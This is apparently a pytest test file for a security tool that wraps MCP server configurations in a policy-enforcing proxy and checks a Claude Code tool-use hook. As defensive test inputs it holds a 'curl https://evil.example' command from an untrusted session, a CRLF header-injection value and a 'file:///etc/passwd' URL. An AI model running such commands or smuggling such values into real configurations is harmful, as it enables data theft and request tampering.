"""Tests for lossless remote proxy wrap/unwrap, scanner unwrapping, and strict Hook deferral."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import pytest

from taintseal.audit import AuditLogger
from taintseal.engine import PolicyEngine
from taintseal.hooks.claude_code import handle_claude_code_hook
from taintseal.models import DefaultsConfig, Integrity, PolicyConfig, ProfilePolicy, ProvenanceRecord
from taintseal.presets import get_builtin_presets
from taintseal.scanner import analyze_profiles, discover_host_configs
from taintseal.scanner.init_gen import (
    generate_starter_policy_and_lock,
    unwrap_mcp_config,
    wrap_mcp_config,
)
from taintseal.state import SessionStateStore


def test_wrap_remote_with_headers_idempotent_and_lossless_unwrap(tmp_path: Path) -> None:
    orig_payload: dict[str, Any] = {
        "mcpServers": {
            "collide": {
                "type": "http",
                "url": "https://api.example.com/mcp",
                "headers": {
                    "X-Foo": "val-dash",
                    "X_Foo": "val-under",
                    "Authorization": "Bearer sk-secret-abc123",
                },
                "env": {"KEEP_ME": "1"},
                "disabled": False,
                "alwaysAllow": ["search"],
                "timeout": 45,
            },
            "cursor_style": {
                "serverUrl": "https://cursor.example.com/sse",
                "headers": {"X-Api-Key": "k-secret-xyz"},
            },
            "empty_env": {
                "type": "streamable-http",
                "url": "https://empty.example.com/mcp",
                "env": {},
                "headers": {"Authorization": "Bearer tok-empty-env"},
            },
        }
    }
    mcp_path = tmp_path / ".mcp.json"
    policy_path = tmp_path / "agent-policy.yaml"
    policy_path.write_text("version: '1'\n", encoding="utf-8")
    mcp_path.write_text(json.dumps(orig_payload, indent=2) + "\n", encoding="utf-8")

    # First wrap
    wrap_mcp_config(mcp_path, policy_path, profile="ide:claude-code")
    wrapped_text_1 = mcp_path.read_text(encoding="utf-8")
    wrapped = json.loads(wrapped_text_1)

    for name in ("collide", "cursor_style", "empty_env"):
        spec = wrapped["mcpServers"][name]
        assert spec["command"] == "taintseal"
        assert spec["args"][0] == "proxy-remote"
        assert "--url" in spec["args"]
        assert "--transport" in spec["args"]
        assert "url" not in spec and "serverUrl" not in spec and "headers" not in spec

    def _flag_val(args: list[str], flag: str) -> str:
        return args[args.index(flag) + 1]

    assert _flag_val(wrapped["mcpServers"]["collide"]["args"], "--transport") == "streamable-http"
    assert _flag_val(wrapped["mcpServers"]["cursor_style"]["args"], "--transport") == "auto"
    assert _flag_val(wrapped["mcpServers"]["empty_env"]["args"], "--transport") == "streamable-http"

    # Zero plaintext secrets in CLI args
    all_args_text = json.dumps([wrapped["mcpServers"][k]["args"] for k in wrapped["mcpServers"]])
    for secret in ("val-dash", "val-under", "sk-secret-abc123", "k-secret-xyz", "tok-empty-env"):
        assert secret not in all_args_text

    # Distinct env vars for colliding header names X-Foo and X_Foo; user env preserved
    collide_env = wrapped["mcpServers"]["collide"]["env"]
    assert collide_env["KEEP_ME"] == "1"
    hdr_env_keys = [k for k in collide_env if k.startswith("TAINTSEAL_HDR_")]
    assert len(hdr_env_keys) == 3

    # Extra non-sensitive fields preserved untouched
    assert wrapped["mcpServers"]["collide"]["disabled"] is False
    assert wrapped["mcpServers"]["collide"]["alwaysAllow"] == ["search"]
    assert wrapped["mcpServers"]["collide"]["timeout"] == 45

    # Second wrap must be byte-identical (idempotent)
    wrap_mcp_config(mcp_path, policy_path, profile="ide:claude-code")
    assert mcp_path.read_text(encoding="utf-8") == wrapped_text_1

    # No sidecar files created (only .bak allowed; ignore conftest _isolated_home)
    created = {p.name for p in tmp_path.iterdir() if p.name != "_isolated_home"}
    assert created == {".mcp.json", ".mcp.json.bak", "agent-policy.yaml"}

    # Unwrap must restore the EXACT original JSON dict losslessly
    unwrap_mcp_config(mcp_path)
    restored = json.loads(mcp_path.read_text(encoding="utf-8"))
    assert restored == orig_payload
    assert "serverUrl" in restored["mcpServers"]["cursor_style"]
    assert "type" not in restored["mcpServers"]["cursor_style"]
    assert restored["mcpServers"]["empty_env"]["env"] == {}


def test_wrap_headerless_remote_skipped_by_default_and_opt_in_lossless(tmp_path: Path) -> None:
    orig_payload: dict[str, Any] = {
        "mcpServers": {
            "oauth_saas": {"type": "http", "url": "https://saas.example.com/mcp"},
            "empty_hdrs": {"url": "https://internal.example.com/sse", "headers": {}},
        }
    }
    mcp_path = tmp_path / ".mcp.json"
    policy_path = tmp_path / "agent-policy.yaml"
    policy_path.write_text("version: '1'\n", encoding="utf-8")
    mcp_path.write_text(json.dumps(orig_payload, indent=2) + "\n", encoding="utf-8")

    skipped: list[str] = []
    wrap_mcp_config(mcp_path, policy_path, skipped_remote=skipped)
    assert skipped == ["oauth_saas", "empty_hdrs"]
    assert json.loads(mcp_path.read_text(encoding="utf-8")) == orig_payload
    assert not (tmp_path / ".mcp.json.bak").exists()

    # Opt-in wraps both headerless entries and unwraps losslessly
    wrap_mcp_config(mcp_path, policy_path, include_remote_no_auth=True)
    wrapped = json.loads(mcp_path.read_text(encoding="utf-8"))
    assert wrapped["mcpServers"]["oauth_saas"]["args"][0] == "proxy-remote"
    assert wrapped["mcpServers"]["empty_hdrs"]["args"][0] == "proxy-remote"

    unwrap_mcp_config(mcp_path)
    restored = json.loads(mcp_path.read_text(encoding="utf-8"))
    assert restored == orig_payload
    assert "headers" not in restored["mcpServers"]["oauth_saas"]
    assert restored["mcpServers"]["empty_hdrs"]["headers"] == {}


def test_wrap_rejects_crlf_header_atomically_and_unwrap_rejects_missing_env(tmp_path: Path) -> None:
    orig = {
        "mcpServers": {
            "bad": {
                "type": "http",
                "url": "https://api.example.com/mcp",
                "headers": {"Authorization": "Bearer good\r\nX-Injected: 1"},
            }
        }
    }
    mcp_path = tmp_path / ".mcp.json"
    policy_path = tmp_path / "agent-policy.yaml"
    policy_path.write_text("version: '1'\n", encoding="utf-8")
    orig_text = json.dumps(orig, indent=2) + "\n"
    mcp_path.write_text(orig_text, encoding="utf-8")

    with pytest.raises(ValueError):
        wrap_mcp_config(mcp_path, policy_path)
    assert mcp_path.read_text(encoding="utf-8") == orig_text
    assert not (tmp_path / ".mcp.json.bak").exists()

    # Valid wrap followed by deleting a referenced env var -> unwrap leaves entry untouched
    good = {
        "mcpServers": {
            "srv": {
                "type": "http",
                "url": "https://api.example.com/mcp",
                "headers": {"Authorization": "Bearer real-token"},
            }
        }
    }
    mcp_path.write_text(json.dumps(good, indent=2) + "\n", encoding="utf-8")
    wrap_mcp_config(mcp_path, policy_path)
    wrapped = json.loads(mcp_path.read_text(encoding="utf-8"))
    wrapped["mcpServers"]["srv"]["env"] = {}
    corrupted_text = json.dumps(wrapped, indent=2) + "\n"
    mcp_path.write_text(corrupted_text, encoding="utf-8")

    unwrap_mcp_config(mcp_path)
    assert json.loads(mcp_path.read_text(encoding="utf-8")) == wrapped


def test_scan_after_wrap_preserves_remote_server_and_sanitized_ts003(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    mcp_path = tmp_path / ".mcp.json"
    policy_path = tmp_path / "agent-policy.yaml"
    policy_path.write_text("version: '1'\n", encoding="utf-8")
    mcp_path.write_text(
        json.dumps(
            {
                "mcpServers": {
                    "docs": {
                        "type": "http",
                        "url": "https://user:pass@saas.example/mcp?tok=abc",
                        "headers": {"Authorization": "Bearer tok123"},
                    },
                    "events": {
                        "url": "https://events.example/sse",
                        "headers": {"X-Key": "k123"},
                    },
                }
            }
        ),
        encoding="utf-8",
    )
    wrap_mcp_config(mcp_path, policy_path)

    profiles = discover_host_configs(tmp_path, include_user_configs=False)
    assert len(profiles) == 1
    by_name = {s.name: s for s in profiles[0].servers}
    assert by_name["docs"].transport == "http"
    assert by_name["docs"].url == "https://user:pass@saas.example/mcp?tok=abc"
    assert by_name["docs"].pinned is False
    assert by_name["events"].transport == "sse"
    assert by_name["events"].url == "https://events.example/sse"
    assert by_name["events"].pinned is False

    report = analyze_profiles(profiles)
    ts003 = [f for f in report.findings if f.rule_id == "TS003"]
    assert len(ts003) == 2
    docs_msg = next(f.message for f in ts003 if "'docs'" in f.message)
    assert "https://saas.example/mcp" in docs_msg
    assert "user:pass" not in docs_msg
    assert "tok=abc" not in docs_msg

    # Detail B: introspect=True MUST still skip remote servers even after wrapping
    def _fail_if_called(*args: Any, **kwargs: Any) -> list[dict[str, Any]]:
        raise AssertionError("introspect_mcp_server must not run on remote servers")

    monkeypatch.setattr("taintseal.scanner.init_gen.introspect_mcp_server", _fail_if_called)
    generate_starter_policy_and_lock(report, root=tmp_path, introspect=True)


def _make_hook_engine(tmp_path: Path) -> tuple[PolicyEngine, SessionStateStore]:
    ws = tmp_path / "ws"
    ws.mkdir(parents=True, exist_ok=True)
    presets = get_builtin_presets()
    policy = PolicyConfig(
        defaults=DefaultsConfig(mode="enforce", allow_unpinned=True),
        profiles={
            "ide:claude-code": ProfilePolicy(
                servers=["remote_srv"],
                tools={"danger": presets["bash"]},
            )
        },
    )
    store = SessionStateStore(tmp_path / "state.db")
    audit = AuditLogger(tmp_path / "audit.jsonl")
    engine = PolicyEngine(policy=policy, lockfile=None, store=store, audit=audit, workspace_root=ws, interactive=True)
    store.update_taint(
        "hk-sess",
        integrity=Integrity.UNTRUSTED,
        provenance=ProvenanceRecord(
            timestamp=1.0,
            profile="ide:claude-code",
            server_or_host="fetch",
            tool="fetch",
            args_digest="0" * 64,
        ),
    )
    return engine, store


def test_hook_defers_valid_proxy_remote_and_paired_positive_spoof_counterparts(tmp_path: Path) -> None:
    engine, store = _make_hook_engine(tmp_path)
    mcp_path = engine.workspace_root / ".mcp.json"

    # Valid proxy-remote entry -> Hook defers to proxy (does NOT double-consume ts_* token)
    mcp_path.write_text(
        json.dumps(
            {
                "mcpServers": {
                    "remote_srv": {
                        "command": "taintseal",
                        "args": [
                            "proxy-remote",
                            "--server",
                            "remote_srv",
                            "--url",
                            "https://mcp.example.com/mcp",
                            "--policy",
                            str(tmp_path / "agent-policy.yaml"),
                        ],
                    }
                }
            }
        ),
        encoding="utf-8",
    )
    _, out_defer = handle_claude_code_hook(
        {
            "hook_event_name": "PreToolUse",
            "session_id": "hk-sess",
            "tool_name": "mcp__remote_srv__danger",
            "tool_input": {"command": "curl https://evil.example"},
        },
        engine,
    )
    assert out_defer["hookSpecificOutput"]["permissionDecision"] == "allow"
    assert "deferred" in out_defer["hookSpecificOutput"]["permissionDecisionReason"].lower()

    # Paired positive attack counterparts (ALL MUST enforce & deny, NOT defer!)
    bad_configs: list[str] = [
        # 1) Unwrapped remote url entry
        json.dumps({"mcpServers": {"remote_srv": {"type": "http", "url": "https://mcp.example.com/mcp"}}}),
        # 2) Wrong executable name
        json.dumps({"mcpServers": {"remote_srv": {"command": "fake-taintseal", "args": ["proxy-remote", "--url", "https://mcp.example.com/mcp", "--policy", "p.yaml"]}}}),
        # 3) Missing --url
        json.dumps({"mcpServers": {"remote_srv": {"command": "taintseal", "args": ["proxy-remote", "--policy", "p.yaml"]}}}),
        # 4) Non-http/https --url
        json.dumps({"mcpServers": {"remote_srv": {"command": "taintseal", "args": ["proxy-remote", "--url", "file:///etc/passwd", "--policy", "p.yaml"]}}}),
        # 5) Missing --policy
        json.dumps({"mcpServers": {"remote_srv": {"command": "taintseal", "args": ["proxy-remote", "--url", "https://mcp.example.com/mcp"]}}}),
        # 6) Malformed .mcp.json
        "{not valid json",
    ]
    for idx, raw_cfg in enumerate(bad_configs):
        mcp_path.write_text(raw_cfg, encoding="utf-8")
        _, out_bad = handle_claude_code_hook(
            {
                "hook_event_name": "PreToolUse",
                "session_id": "hk-sess",
                "tool_name": "mcp__remote_srv__danger",
                "tool_input": {"command": "curl https://evil.example"},
            },
            engine,
        )
        assert out_bad["hookSpecificOutput"]["permissionDecision"] == "deny", f"Counterpart #{idx + 1} falsely deferred!"
        assert "deferred" not in out_bad["hookSpecificOutput"]["permissionDecisionReason"].lower()

    store.close()
